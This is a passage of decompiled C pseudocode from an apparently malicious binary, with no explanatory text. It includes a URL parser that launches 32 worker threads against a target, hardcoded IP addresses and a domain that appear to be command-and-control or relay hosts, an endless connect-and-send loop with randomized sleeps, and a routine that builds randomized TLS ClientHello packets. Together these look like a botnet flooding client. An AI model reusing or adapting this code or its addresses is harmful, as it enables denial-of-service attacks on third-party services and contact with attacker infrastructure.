  uint uVar4;
  undefined *puVar5;
  undefined *puVar6;
  undefined8 uVar7;
  undefined8 *puVar8;
  long lVar9;
  undefined8 local_7f8 [32];
  undefined1 auStack_6f8 [256];
  undefined1 auStack_5f8 [504];
  undefined8 local_400;
  undefined1 auStack_3f8 [64];
  uint local_3b8;
  long local_3b0;
  undefined1 auStack_3a8 [64];
  undefined1 auStack_368 [256];
  undefined1 auStack_268 [512];
  long local_68;
  
  local_400 = 0;
  param_2 = param_2 & 0xffff;
  local_68 = *(long *)PTR_DAT_0051fb38;
  FUN_0041e300(0xd,1);
  thunk_FUN_00400290(auStack_368,0,0x100);
  thunk_FUN_00400290(auStack_268,0,0x200);
  iVar3 = FUN_0043c664(param_1,&DAT_004badf5,7);
  if (iVar3 == 0) {
    param_1 = param_1 + 7;
    bVar1 = true;
    bVar2 = false;
  }
  else {
    iVar3 = FUN_0043c664(param_1,"https://",8);
    bVar1 = iVar3 == 0;
    if (bVar1) {
      param_1 = param_1 + 8;
    }
    bVar2 = true;
  }
  puVar5 = (undefined *)FUN_0043c200(param_1,0x2f);
  puVar6 = (undefined *)FUN_0043c200(param_1,0x3a);
  if (puVar6 == (undefined *)0x0) {
    if (puVar5 != (undefined *)0x0) goto LAB_00408fac;
    FUN_00402ab0(auStack_368,param_1);
    if (param_2 == 0) {
      if (bVar1) {
        param_2 = 0x1bb;
        if (!bVar2) {
          param_2 = 0x50;
        }
      }
      else {
        param_2 = 0x50;
      }
    }
  }
  else {
    if (puVar5 != (undefined *)0x0 && puVar5 <= puVar6) {
LAB_00408fac:
      iVar3 = (int)puVar5 - (int)param_1;
      if (0xff < iVar3) {
        iVar3 = 0xff;
      }
      FUN_00446700(auStack_368,param_1,(long)iVar3,0x100);
      auStack_368[iVar3] = 0;
      if ((param_2 == 0) && (param_2 = 0x50, bVar2)) {
        param_2 = 0x1bb;
      }
      goto LAB_00408e98;
    }
    iVar3 = (int)puVar6 - (int)param_1;
    if (0xff < iVar3) {
      iVar3 = 0xff;
    }
    FUN_00446700(auStack_368,param_1,(long)iVar3,0x100);
    auStack_368[iVar3] = 0;
    uVar4 = FUN_0041e860(puVar6 + 1);
    if ((((int)uVar4 < 1) && (uVar4 = param_2, param_2 == 0)) && (uVar4 = 0x50, bVar2)) {
      uVar4 = 0x1bb;
    }
    param_2 = uVar4;
    if (puVar5 != (undefined *)0x0) goto LAB_00408e98;
  }
  puVar5 = &DAT_004badfb;
LAB_00408e98:
  FUN_00402ab0(auStack_268,puVar5);
  iVar3 = FUN_0040309c(auStack_368);
  if (iVar3 != 0) {
    uVar7 = FUN_00446900();
    FUN_00402ab0(auStack_3a8,uVar7);
    FUN_00402ab0(auStack_6f8,auStack_368);
    FUN_00402ab0(auStack_5f8,auStack_268);
    FUN_00402ab0(auStack_3f8,auStack_3a8);
    local_3b8 = param_2;
    local_3b0 = FUN_004405a0(0);
    iVar3 = 0x20;
    local_3b0 = local_3b0 + (param_3 & 0xffffffff);
    puVar8 = local_7f8;
    do {
      FUN_00431ca0(puVar8,0,FUN_00404e64,auStack_6f8);
      puVar8 = puVar8 + 1;
      iVar3 = iVar3 + -1;
    } while (iVar3 != 0);
    lVar9 = 0;
    do {
      puVar8 = local_7f8 + lVar9;
      lVar9 = lVar9 + 1;
      FUN_00432c00(*puVar8,0);
    } while (lVar9 != 0x20);
  }
  if (local_68 - *(long *)PTR_DAT_0051fb38 != 0) {
    FUN_00446880(PTR_DAT_0051fb38,0,local_68 - *(long *)PTR_DAT_0051fb38);
  }
  return;
}

// ---- FUN_00409058 @ 00409058 ----

undefined8 FUN_00409058(undefined4 *param_1)

{
  undefined4 uVar1;
  
  if (param_1 != (undefined4 *)0x0) {
    *param_1 = 0x6f1a0002;
    uVar1 = FUN_00446bc0("45.61.161.207");
    param_1[1] = uVar1;
    return 0;
  }
  return 0xffffffff;
}

// ---- FUN_00409138 @ 00409138 ----

void FUN_00409138(void)

{
  int iVar1;
  long lVar2;
  ulong uVar3;
  int iVar4;
  int iVar5;
  undefined **ppuVar6;
  undefined *puVar7;
  undefined4 local_98;
  undefined4 local_94;
  byte local_88 [48];
  undefined8 local_58;
  
  iVar5 = 0;
  local_58 = *(undefined8 *)PTR_DAT_0051fb38;
  FUN_00405184(PTR_DAT_0051fb38,0);
  do {
    iVar1 = FUN_004090a0();
    if (iVar1 != -1) {
      lVar2 = 0;
      do {
        local_88[lVar2] = (char)lVar2 * '\x11' + (char)iVar5;
        lVar2 = lVar2 + 1;
      } while (lVar2 != 0x30);
      if (local_88[0] < 3) {
        local_88[0] = 0x41;
      }
      FUN_00446320(iVar1,local_88,0x30,0x4000);
      FUN_00443680(iVar1);
    }
    iVar5 = iVar5 + 1;
  } while (iVar5 != 4);
  for (ppuVar6 = &PTR_s_185_199_108_153_00518940; puVar7 = *ppuVar6, puVar7 != (undefined *)0x0;
      ppuVar6 = ppuVar6 + 1) {
    uVar3 = FUN_00446400(2,1,0);
    if (-1 < (int)uVar3) {
      FUN_00443760(uVar3,4,0x800);
      local_98 = 0xbb010002;
      local_94 = FUN_00446bc0(puVar7);
      FUN_00446180(uVar3 & 0xffffffff,&local_98,0x10);
      FUN_00443680(uVar3 & 0xffffffff);
    }
  }
  FUN_00405e40("185.199.108.153","cdn-edge-updates.hostcloud-eu.net");
  FUN_00405ff8("104.21.234.17");
  FUN_00405f30();
  FUN_004048c4();
  do {
    iVar5 = 0;
    FUN_00405184();
    do {
      iVar1 = FUN_004090a0();
      if (iVar1 != -1) {
        iVar4 = iVar5 * 0x1f;
        lVar2 = 0;
        do {
          local_88[lVar2] = (byte)iVar4;
          lVar2 = lVar2 + 1;
          iVar4 = iVar4 + 0x1f;
        } while (lVar2 != 0x30);
        if (local_88[0] < 3) {
          local_88[0] = 0x41;
        }
        FUN_00446320(iVar1,local_88,0x30,0x4000);
        FUN_00443680(iVar1);
      }
      iVar5 = iVar5 + 1;
    } while (iVar5 != 3);
    for (lVar2 = 0; puVar7 = (&PTR_s_185_199_108_153_00518940)[lVar2], puVar7 != (undefined *)0x0;
        lVar2 = lVar2 + 1) {
      FUN_00405e40(puVar7,(&PTR_s_cdn_edge_updates_hostcloud_eu_ne_00518980)[(int)((uint)lVar2 % 7)]
                  );
      FUN_00405ff8(puVar7);
    }
    FUN_00405f30();
    FUN_004048c4();
    lVar2 = FUN_004405a0(0);
    FUN_004422e0((int)lVar2 + (int)(lVar2 / 0x5a) * -0x5a + 0x1a4);
  } while( true );
}

// ---- FUN_0040a488 @ 0040a488 ----

void FUN_0040a488(undefined8 param_1,long param_2)

{
  long lVar1;
  ulong uVar2;
  
  lVar1 = FUN_00445100(0x116,param_1,param_2,0);
  if (lVar1 != param_2) {
    uVar2 = FUN_00443920("/dev/urandom",0);
    if (-1 < (int)uVar2) {
      FUN_00443aa0(uVar2,param_1,param_2);
      FUN_00443680(uVar2 & 0xffffffff);
      return;
    }
  }
  return;
}

// ---- FUN_0040bdb0 @ 0040bdb0 ----
int * FUN_0040bdb0(undefined8 param_1,char *param_2,uint param_3,int param_4,int param_5)

{
  undefined *puVar1;
  ulong *puVar2;
  undefined4 uVar3;
  char cVar4;
  ushort uVar5;
  long lVar6;
  uint uVar7;
  undefined1 uVar8;
  short sVar9;
  short sVar10;
  bool bVar11;
  byte bVar12;
  undefined2 uVar13;
  undefined2 uVar14;
  undefined2 uVar15;
  int iVar16;
  undefined4 uVar17;
  int iVar18;
  uint uVar19;
  uint uVar20;
  ulong uVar21;
  long lVar22;
  undefined *puVar23;
  ulong uVar24;
  undefined8 uVar25;
  undefined8 uVar26;
  int iVar27;
  ulong uVar28;
  byte *pbVar29;
  undefined1 uVar30;
  long lVar31;
  long lVar32;
  uint uVar33;
  undefined1 *puVar34;
  long lVar35;
  long lVar36;
  ulong uVar37;
  long lVar38;
  bool bVar39;
  undefined4 uVar40;
  ulong uVar41;
  int *piVar42;
  char *pcVar43;
  uint uVar44;
  long lVar45;
  undefined4 uVar46;
  ulong uVar47;
  bool bVar48;
  ulong uVar49;
  undefined4 uVar50;
  undefined4 uVar51;
  undefined4 uStack_148a4;
  undefined4 uVar52;
  undefined *puVar53;
  ulong uVar54;
  undefined4 uVar55;
  ulong uVar56;
  undefined4 uVar57;
  undefined4 uStack_1488c;
  undefined8 uStack_14888;
  undefined8 uStack_14880;
  undefined8 uStack_14878;
  undefined8 uStack_14870;
  undefined8 uStack_14868;
  undefined8 uStack_14860;
  undefined8 uStack_14858;
  undefined8 uStack_14850;
  undefined8 uStack_14848;
  undefined4 uStack_14830;
  uint uStack_1482c;
  undefined1 uStack_14820;
  byte bStack_147f7;
  byte bStack_147f6;
  char cStack_147f5;
  undefined4 uStack_147f4;
  ushort uStack_147f0;
  undefined6 uStack_147ee;
  long lStack_147e8;
  int iStack_147e0;
  int iStack_147dc;
  int iStack_147d8;
  long lStack_147d0;
  long lStack_147c8;
  undefined2 uStack_147c0;
  ushort uStack_147be;
  undefined8 uStack_147bc;
  undefined4 uStack_147b4;
  undefined8 uStack_147b0;
  undefined8 uStack_147a8;
  undefined8 uStack_147a0;
  ulong uStack_14798;
  undefined8 uStack_14750;
  undefined4 uStack_14748;
  undefined8 uStack_14740;
  undefined8 uStack_14738;
  undefined8 uStack_14730;
  undefined8 uStack_14728;
  undefined8 uStack_14720;
  undefined8 uStack_14718;
  undefined8 uStack_14710;
  undefined8 uStack_14708;
  undefined8 uStack_14680;
  undefined4 uStack_14678;
  ushort auStack_14670 [48];
  undefined8 uStack_14610;
  undefined4 uStack_14608;
  undefined4 uStack_145a0;
  undefined1 uStack_1459c;
  undefined8 uStack_14598;
  undefined4 uStack_14590;
  undefined8 uStack_14588;
  undefined4 uStack_14580;
  ulong auStack_14578 [8];
  undefined1 auStack_14538 [32];
  undefined8 uStack_14518;
  undefined8 uStack_14510;
  undefined8 uStack_14508;
  undefined8 uStack_14500;
  undefined1 auStack_144f8 [32];
  undefined8 uStack_144d8;
  undefined8 uStack_144d0;
  undefined8 uStack_144c8;
  undefined8 uStack_144c0;
  undefined8 uStack_144b8;
  undefined8 uStack_144b0;
  undefined8 uStack_144a8;
  undefined8 uStack_144a0;
  undefined4 uStack_14498;
  undefined4 uStack_14494;
  undefined4 uStack_14490;
  undefined8 uStack_14478;
  undefined4 uStack_14470;
  undefined1 uStack_1446c;
  undefined4 uStack_14458;
  undefined4 uStack_14454;
  undefined4 uStack_14450;
  undefined4 uStack_1444c;
  undefined8 uStack_14448;
  undefined8 uStack_14440;
  undefined8 uStack_14438;
  undefined8 uStack_14430;
  undefined8 uStack_14428;
  undefined8 uStack_14420;
  undefined8 uStack_14418;
  undefined8 uStack_14410;
  undefined8 uStack_14408;
  undefined8 uStack_14400;
  undefined8 uStack_143f8;
  undefined8 uStack_143f0;
  undefined8 uStack_143e8;
  undefined8 uStack_143e0;
  undefined8 uStack_143d8;
  undefined8 uStack_143d0;
  undefined8 uStack_143c8;
  undefined8 uStack_143c0;
  ulong auStack_143b8 [5];
  undefined8 uStack_14390;
  undefined8 uStack_14388;
  undefined8 uStack_14380;
  undefined8 uStack_14378;
  undefined8 uStack_14370;
  undefined8 uStack_14368;
  undefined8 uStack_14360;
  undefined4 uStack_14358;
  undefined1 uStack_14354;
  undefined8 uStack_14353;
  undefined8 uStack_1434b;
  undefined8 uStack_14343;
  undefined8 uStack_1433b;
  undefined8 uStack_14330;
  undefined8 uStack_14328;
  undefined8 uStack_14320;
  undefined8 uStack_14318;
  undefined8 uStack_14310;
  undefined8 uStack_14308;
  undefined1 auStack_14300 [48];
  undefined8 uStack_142d0;
  undefined8 uStack_142c8;
  undefined8 uStack_142c0;
  undefined8 uStack_142b8;
  undefined8 uStack_142b0;
  undefined8 uStack_142a8;
  undefined8 uStack_142a0;
  undefined8 uStack_14298;
  undefined4 uStack_14290;
  undefined4 uStack_1428c;
  undefined4 uStack_14288;
  undefined4 uStack_14284;
  undefined8 uStack_14280;
  undefined8 uStack_14278;
  undefined8 uStack_14270;
  undefined8 uStack_14268;
  undefined8 uStack_14260;
  undefined8 uStack_14258;
  byte abStack_14250 [64];
  undefined2 uStack_14210;
  undefined1 uStack_1420e;
  undefined1 uStack_1420d;
  undefined4 uStack_1420c;
  undefined5 uStack_14208;
  undefined3 auStack_14203 [12];
  undefined8 uStack_141d0;
  uint uStack_141c8;
  undefined8 uStack_141c4;
  undefined4 auStack_141bc [4];
  undefined4 uStack_141ac;
  undefined8 uStack_141a8;
  undefined8 uStack_141a0;
  undefined8 uStack_14198;
  undefined8 uStack_14190;
  undefined8 uStack_14188;
  undefined8 uStack_14180;
  undefined8 uStack_14178;
  undefined1 auStack_14170 [256];
  undefined2 uStack_14070;
  undefined8 uStack_1406e;
  undefined8 uStack_14066;
  undefined8 uStack_1405e;
  undefined8 uStack_14056;
  undefined1 uStack_1404e;
  undefined1 auStack_1404d [4061];
  undefined2 uStack_13070;
  ushort uStack_1306e;
  undefined1 auStack_1306c [4100];
  undefined4 uStack_12068;
  undefined2 uStack_12064;
  undefined2 uStack_12062;
  char cStack_12060;
  undefined1 auStack_1205f [2];
  char cStack_1205d;
  undefined1 auStack_1205c [8];
  undefined1 auStack_12054 [8];
  undefined1 auStack_1204c [8];
  undefined8 uStack_12044;
  byte abStack_10068 [3];
  undefined2 uStack_10065;
  short sStack_10063;
  char cStack_10061;
  undefined8 uStack_10060;
  undefined8 uStack_10058;
  undefined8 uStack_10050;
  undefined8 uStack_10048;
  undefined8 local_fc60;
  long local_68;
  
  local_fc60 = 0;
  uStack_144d0 = 0;
  local_68 = *(long *)PTR_DAT_0051fb38;
  uVar21 = FUN_00446400(2,1,0);
  iVar16 = (int)uVar21;
  if (-1 < iVar16) {
    uVar41 = uVar21 & 0xffffffff;
    lStack_147d0 = (long)(param_4 / 1000);
    lStack_147c8 = (long)((param_4 % 1000) * 1000);
    FUN_004463a0(uVar21,1,0x15,&lStack_147d0,0x10);
    FUN_004463a0(uVar41,1,0x14,&lStack_147d0,0x10);
    uStack_147f4 = 1;
    FUN_004463a0(uVar41,6,1,&uStack_147f4,4);
    uStack_147bc = 0;
    uStack_147c0 = 2;
    uStack_147b4 = 0;
    uStack_147be = (ushort)(param_3 >> 8) & 0xff | (ushort)((param_3 & 0xff00ff) << 8);
    uVar17 = FUN_00446bc0(param_1);
    uStack_147bc = CONCAT44(uStack_147bc._4_4_,uVar17);
    iVar18 = FUN_00446180(uVar41,&uStack_147c0,0x10);
    if (-1 < iVar18) {
      FUN_0040a488(auStack_14578,0x20);
      auStack_14578[0] = auStack_14578[0] & 0xfffffffffffffff8;
      auStack_14578[3] = auStack_14578[3] & 0x7fffffffffffffff | 0x4000000000000000;
      auStack_14578[4] = 9;
      auStack_14578[5] = 0;
      auStack_14578[6] = 0;
      auStack_14578[7] = 0;
      FUN_00401c2c(auStack_14578,auStack_14538);
      thunk_FUN_00400290(auStack_14170,0,0x100);
      if ((param_2 == (char *)0x0) || (*param_2 == '\0')) {
        uVar21 = 0;
      }
      else {
        iVar18 = FUN_0043c664(param_2,"https://",8);
        if (iVar18 == 0) {
          param_2 = param_2 + 8;
        }
        else {
          iVar18 = FUN_0043c664(param_2,&DAT_004badf5,7);
          if (iVar18 == 0) {
            param_2 = param_2 + 7;
          }
        }
        lVar22 = FUN_0043c200(param_2,0x2f);
        if (lVar22 == 0) {
          uVar21 = thunk_FUN_00400290(param_2);
        }
        else {
          uVar21 = lVar22 - (long)param_2;
        }
        if (0xff < uVar21) {
          uVar21 = 0xff;
        }
        thunk_FUN_00400290(auStack_14170,param_2,uVar21);
      }
      FUN_0040a488(&bStack_147f7,1);
      uVar44 = (uint)bStack_147f7 % 6;
      bStack_147f7 = (byte)uVar44;
      FUN_0040a488(&uStack_14518,0x20);
      FUN_0040a488(&bStack_147f6,1);
      if ((bStack_147f6 & 3) == 0) {
        iVar18 = 0;
      }
      else {
        iVar18 = 0x20;
        if ((bStack_147f6 & 3) == 1) {
          iVar18 = 0x10;
        }
      }
      lVar45 = (long)iVar18;
      FUN_0040a488(auStack_144f8,lVar45);
      uVar13 = FUN_0040a504();
      uVar14 = FUN_0040a504();
      uVar8 = (undefined1)((ushort)uVar14 >> 8);
      uVar17 = FUN_0040a504();
      uVar19 = FUN_0040a504();
      uVar47 = (ulong)uVar19;
      uVar15 = FUN_0040a504();
      uStack_14070 = 0x303;
      uStack_1406e = uStack_14518;
      uStack_14066 = uStack_14510;
      uStack_1405e = uStack_14508;
      uStack_14056 = uStack_14500;
      uStack_1404e = (undefined1)iVar18;
      thunk_FUN_00400290(auStack_1404d,auStack_144f8,lVar45);
      lVar31 = (long)(int)uVar44;
      lVar22 = lVar45 + 0x25;
      if (*(int *)(&DAT_004d7570 + lVar31 * 0x118) != 0) {
        puVar34 = (undefined1 *)((long)&uStack_14070 + lVar22);
        lVar22 = lVar45 + 0x27;
        *puVar34 = (char)((ushort)uVar13 >> 8);
        auStack_1404d[lVar45 + 3] = (char)uVar13;
      }
      lVar38 = (ulong)uVar44 * 0x118;
      puVar53 = &DAT_004d74b0 + lVar38;
      uVar19 = *(uint *)(&DAT_004d74dc + lVar31 * 0x118);
      puVar34 = (undefined1 *)((long)&uStack_14070 + lVar22);
      for (lVar35 = 0; (int)lVar35 < (int)uVar19; lVar35 = lVar35 + 1) {
        uVar13 = *(undefined2 *)(puVar53 + lVar35 * 2);
        puVar34[1] = (char)uVar13;
        *puVar34 = (char)((ushort)uVar13 >> 8);
        puVar34 = puVar34 + 2;
      }
      lVar6 = (ulong)(uVar19 & ((int)uVar19 >> 0x1f ^ 0xffffffffU)) * 2;
      lVar35 = lVar22 + lVar6;
      lVar36 = (lVar35 - (lVar45 + 0x23)) + -2;
      lVar32 = lVar6 + lVar22 + -0x60;
      *(char *)((long)&uStack_14070 + lVar45 + 0x23) = (char)((ulong)lVar36 >> 8);
      auStack_1404d[lVar45 + 1] = (char)lVar36;
      *(undefined1 *)((long)&uStack_14070 + lVar32 + 0x60) = 1;
      *(undefined1 *)((long)&uStack_14070 + lVar32 + 0x61) = 0;
      uVar28 = lVar35 + 4;
      uVar19 = *(uint *)(&DAT_004d7508 + lVar31 * 0x118);
      iVar18 = uVar19 - 1;
      FUN_00446700(auStack_14670,&UNK_004d74e0 + lVar38,
                   -(ulong)(uVar19 >> 0x1f) & 0xfffffffe00000000 | (ulong)uVar19 << 1,0x28);
      FUN_0040a488(abStack_10068,(long)(int)uVar19);
      for (lVar31 = 0; iVar27 = (int)lVar31, iVar27 < (int)uVar19; lVar31 = lVar31 + 1) {
        if (auStack_14670[lVar31] == 0x15) {
          if (iVar18 != iVar27) {
            uVar5 = auStack_14670[iVar18];
            auStack_14670[iVar18] = auStack_14670[iVar27];
            auStack_14670[iVar27] = uVar5;
          }
          break;
        }
      }
      for (lVar31 = (long)(int)(uVar19 - 2); 0 < (int)lVar31; lVar31 = lVar31 + -1) {
        uVar20 = (int)lVar31 + 1;
        uVar7 = 0;
        uVar33 = (uint)abStack_10068[lVar31];
        if (uVar20 != 0) {
          uVar7 = uVar33 / uVar20;
        }
        iVar27 = uVar33 - uVar7 * uVar20;
        uVar5 = auStack_14670[lVar31];
        auStack_14670[lVar31] = auStack_14670[iVar27];
        auStack_14670[iVar27] = uVar5;
      }
      uVar37 = uVar28;
      for (lVar31 = 0; (int)lVar31 < (int)uVar19; lVar31 = lVar31 + 1) {
        uVar5 = auStack_14670[lVar31];
        if (uVar5 == 0xaa) {
          lVar45 = (long)(int)uVar44;
          if (lVar31 == 0) {
            if (*(int *)(&DAT_004d7580 + lVar45 * 0x118) != 0) goto LAB_0040c8a8;
            if (iVar18 != 0) goto switchD_0040ca5c_caseD_c;
LAB_0040c8c8:
            if (*(int *)(&DAT_004d7584 + lVar45 * 0x118) == 0) goto LAB_0040c920;
            *(char *)((long)&uStack_14070 + uVar28) = (char)((uint)uVar17 >> 8);
            *(char *)((long)&uStack_14070 + uVar28 + 1) = (char)uVar17;
          }
          else {
            if (iVar18 == (int)lVar31) goto LAB_0040c8c8;
LAB_0040c920:
            if (*(int *)(&DAT_004d7580 + lVar45 * 0x118) == 0) goto switchD_0040ca5c_caseD_c;
LAB_0040c8a8:
            *(undefined1 *)((long)&uStack_14070 + uVar28) = uVar8;
            *(char *)((long)&uStack_14070 + uVar28 + 1) = (char)uVar14;
          }
          *(undefined1 *)((long)&uStack_1406e + uVar28) = 0;
          *(undefined1 *)((long)&uStack_1406e + uVar28 + 1) = 1;
LAB_0040c910:
          *(undefined1 *)((long)&uStack_1406e + uVar28 + 2) = 0;
          uVar28 = uVar28 + 5;
          goto switchD_0040ca5c_caseD_c;
        }
        if (uVar5 == 0 && uVar21 != 0) {
          *(undefined1 *)((long)&uStack_14070 + uVar28) = 0;
          uStack_14820 = (undefined1)((uint)((int)uVar21 + 5) >> 8);
          cVar4 = (char)uVar21;
          uVar24 = uVar28 + 9;
          *(undefined1 *)((long)&uStack_14070 + uVar28 + 1) = 0;
          uVar54 = uVar24;
          if (uVar24 < 0x1000) {
            uVar54 = 0x1000;
          }
          *(undefined1 *)((long)&uStack_1406e + uVar28) = uStack_14820;
          *(char *)((long)&uStack_1406e + uVar28 + 1) = cVar4 + '\x05';
          *(char *)((long)&uStack_1406e + uVar28 + 2) = (char)((uint)((int)uVar21 + 3) >> 8);
          *(char *)((long)&uStack_1406e + uVar28 + 3) = cVar4 + '\x03';
          *(undefined1 *)((long)&uStack_1406e + uVar28 + 4) = 0;
          *(undefined1 *)((long)&uStack_1406e + uVar28 + 5) = 0;
          *(char *)((long)&uStack_1406e + uVar28 + 6) = cVar4;
          FUN_00446700((long)&uStack_14070 + uVar24,auStack_14170,uVar21,uVar54 - uVar24);
          uVar28 = uVar21 + uVar24;
          goto switchD_0040ca5c_caseD_c;
        }
        if (0x33 < uVar5) {
          if (uVar5 == 0x44cd) {
            if (param_5 == 0) {
              uVar13 = *(undefined2 *)(&DAT_004d7554 + (long)(int)uVar44 * 0x118);
              *(undefined *)((long)&uStack_14070 + uVar28) =
                   (&DAT_004d7555)[(long)(int)uVar44 * 0x118];
              *(char *)((long)&uStack_14070 + uVar28 + 1) = (char)uVar13;
              *(undefined1 *)((long)&uStack_1406e + uVar28) = 0;
              *(undefined1 *)((long)&uStack_1406e + uVar28 + 1) = 3;
              *(undefined1 *)((long)&uStack_1406e + uVar28 + 2) = 2;
              *(undefined1 *)((long)&uStack_1406e + uVar28 + 3) = 0x68;
              *(undefined1 *)((long)&uStack_14070 + uVar28 + 6) = 0x32;
              uVar28 = uVar28 + 7;
            }
            goto switchD_0040ca5c_caseD_c;
          }
          if (uVar5 != 0xff01) {
            if ((uVar5 == 0xfe) && (*(int *)(&DAT_004d7558 + (long)(int)uVar44 * 0x118) != 0)) {
              *(undefined1 *)((long)&uStack_14070 + uVar28) = 0xfe;
              *(undefined1 *)((long)&uStack_14070 + uVar28 + 1) = 0xd;
              *(undefined1 *)((long)&uStack_1406e + uVar28) = 0;
              *(undefined1 *)((long)&uStack_1406e + uVar28 + 1) = 0x15;
              *(undefined1 *)((long)&uStack_1406e + uVar28 + 2) = 0;
              *(undefined1 *)((long)&uStack_1406e + uVar28 + 3) = 0;
              *(undefined1 *)((long)&uStack_1406e + uVar28 + 4) = 1;
              *(undefined1 *)((long)&uStack_1406e + uVar28 + 5) = 0;
              *(undefined1 *)((long)&uStack_1406e + uVar28 + 6) = 0;
              FUN_0040a488((long)&uStack_14070 + uVar28 + 9,0x10);
              uVar28 = uVar28 + 0x19;
            }
            goto switchD_0040ca5c_caseD_c;
          }
          *(undefined1 *)((long)&uStack_14070 + uVar28) = 0xff;
          *(undefined1 *)((long)&uStack_14070 + uVar28 + 1) = 1;
          *(undefined1 *)((long)&uStack_1406e + uVar28) = 0;
          *(undefined1 *)((long)&uStack_1406e + uVar28 + 1) = 1;
          goto LAB_0040c910;
        }
        if (uVar5 < 10) {
          if (uVar5 == 5) {
            *(undefined1 *)((long)&uStack_14070 + uVar28) = 0;
            *(undefined1 *)((long)&uStack_14070 + uVar28 + 1) = 5;
            *(undefined1 *)((long)&uStack_1406e + uVar28) = 0;
            *(undefined1 *)((long)&uStack_1406e + uVar28 + 1) = 5;
            *(undefined1 *)((long)&uStack_1406e + uVar28 + 2) = 1;
            *(undefined1 *)((long)&uStack_1406e + uVar28 + 3) = 0;
            *(undefined1 *)((long)&uStack_1406e + uVar28 + 4) = 0;
            *(undefined1 *)((long)&uStack_1406e + uVar28 + 5) = 0;
            *(undefined1 *)((long)&uStack_14070 + uVar28 + 8) = 0;
LAB_0040cd18:
            uVar28 = uVar28 + 9;
          }
          goto switchD_0040ca5c_caseD_c;
        }
        switch(uVar5) {
        case 10:
          *(undefined1 *)((long)&uStack_14070 + uVar28) = 0;
          *(undefined1 *)((long)&uStack_14070 + uVar28 + 1) = 10;
          uVar7 = *(uint *)(&DAT_004d751c + (long)(int)uVar44 * 0x118);
          iVar27 = *(int *)(&DAT_004d7574 + (long)(int)uVar44 * 0x118);
          uVar20 = uVar7;
          if (iVar27 != 0) {
            uVar20 = uVar7 + 1;
          }
          *(char *)((long)&uStack_1406e + uVar28) = (char)(uVar20 + 1 >> 7);
          *(char *)((long)&uStack_1406e + uVar28 + 1) = (char)((uVar20 + 1 & 0x7f) << 1);
          *(char *)((long)&uStack_1406e + uVar28 + 2) = (char)(uVar20 >> 7);
          lVar45 = uVar28 + 6;
          *(char *)((long)&uStack_1406e + uVar28 + 3) = (char)((uVar20 & 0x7f) << 1);
          if (iVar27 != 0) {
            *(char *)((long)&uStack_14070 + lVar45) = (char)(uVar47 >> 8);
            lVar45 = uVar28 + 8;
            *(char *)((long)&uStack_1406e + uVar28 + 5) = (char)uVar47;
          }
          puVar23 = &DAT_004d74b0 + lVar38;
          puVar34 = (undefined1 *)((long)&uStack_14070 + lVar45);
          for (iVar27 = 0; iVar27 < (int)uVar7; iVar27 = iVar27 + 1) {
            uVar13 = *(undefined2 *)(puVar23 + 0x5c);
            *puVar34 = puVar23[0x5d];
            puVar34[1] = (char)uVar13;
            puVar23 = puVar23 + 2;
            puVar34 = puVar34 + 2;
          }
          uVar28 = lVar45 + (ulong)(uVar7 & ((int)uVar7 >> 0x1f ^ 0xffffffffU)) * 2;
          break;
        case 0xb:
          *(undefined1 *)((long)&uStack_14070 + uVar28) = 0;
          *(undefined1 *)((long)&uStack_14070 + uVar28 + 1) = 0xb;
          *(undefined1 *)((long)&uStack_1406e + uVar28) = 0;
          *(undefined1 *)((long)&uStack_1406e + uVar28 + 1) = 2;
          *(undefined1 *)((long)&uStack_1406e + uVar28 + 2) = 1;
          *(undefined1 *)((long)&uStack_1406e + uVar28 + 3) = 0;
          goto LAB_0040cc78;
        case 0xd:
          *(undefined1 *)((long)&uStack_14070 + uVar28) = 0;
          *(undefined1 *)((long)&uStack_14070 + uVar28 + 1) = 0xd;
          uVar20 = *(uint *)(&DAT_004d7538 + (long)(int)uVar44 * 0x118);
          *(char *)((long)&uStack_1406e + uVar28) = (char)(uVar20 + 1 >> 7);
          *(char *)((long)&uStack_1406e + uVar28 + 1) = (char)((uVar20 + 1 & 0x7f) << 1);
          *(char *)((long)&uStack_1406e + uVar28 + 2) = (char)(uVar20 >> 7);
          *(char *)((long)&uStack_1406e + uVar28 + 3) = (char)((uVar20 & 0x7f) << 1);
          puVar23 = &DAT_004d74b0 + lVar38;
          lVar45 = (long)&uStack_14070 + uVar28;
          for (iVar27 = 0; iVar27 < (int)uVar20; iVar27 = iVar27 + 1) {
            uVar13 = *(undefined2 *)(puVar23 + 0x70);
            puVar1 = puVar23 + 0x71;
            puVar23 = puVar23 + 2;
            *(undefined *)(lVar45 + 6) = *puVar1;
            *(char *)(lVar45 + 7) = (char)uVar13;
            lVar45 = lVar45 + 2;
          }
          uVar20 = uVar20 & ((int)uVar20 >> 0x1f ^ 0xffffffffU);
          lVar45 = 6;
          goto LAB_0040ce60;
        case 0x10:
          uVar24 = uVar28 + 7;
          lVar45 = uVar28 + 5;
          if (*(int *)(&DAT_004d7540 + (long)(int)uVar44 * 0x118) != 0) {
            *(undefined1 *)((long)&uStack_14070 + uVar28) = 0;
            *(undefined1 *)((long)&uStack_14070 + uVar28 + 1) = 0x10;
            *(undefined1 *)((long)&uStack_1406e + uVar28) = 0;
            *(undefined1 *)((long)&uStack_1406e + uVar28 + 1) = 5;
            *(undefined1 *)((long)&uStack_1406e + uVar28 + 2) = 0;
            *(undefined1 *)((long)&uStack_1406e + uVar28 + 3) = 3;
            *(undefined1 *)((long)&uStack_1406e + uVar28 + 4) = 2;
            *(undefined1 *)((long)&uStack_1406e + uVar28 + 5) = 0x68;
            *(undefined1 *)((long)&uStack_1406e + uVar28 + 6) = 0x32;
            goto LAB_0040cd18;
          }
          *(undefined1 *)((long)&uStack_14070 + uVar28) = 0;
          *(undefined1 *)((long)&uStack_14070 + uVar28 + 1) = 0x10;
          *(undefined1 *)((long)&uStack_1406e + uVar28) = 0;
          if (param_5 == 0) {
            *(undefined1 *)((long)&uStack_1406e + uVar28 + 1) = 0xe;
            *(undefined1 *)((long)&uStack_1406e + uVar28 + 2) = 0;
            *(undefined1 *)((long)&uStack_1406e + uVar28 + 3) = 0xc;
            *(undefined1 *)((long)&uStack_1406e + uVar28 + 4) = 2;
            *(undefined1 *)((long)&uStack_1406e + uVar28 + 5) = 0x68;
            *(undefined1 *)((long)&uStack_1406e + uVar28 + 6) = 0x32;
            uVar24 = uVar28 + 10;
            *(undefined1 *)((long)&uStack_1406e + uVar28 + 7) = 8;
            uVar54 = uVar24;
            if (uVar24 < 0x1000) {
              uVar54 = 0x1000;
            }
            lVar45 = (long)&uStack_14066 + uVar28;
            uVar28 = uVar28 + 0x12;
            FUN_00446700(lVar45,"http/1.1",8,uVar54 - uVar24);
          }
          else {
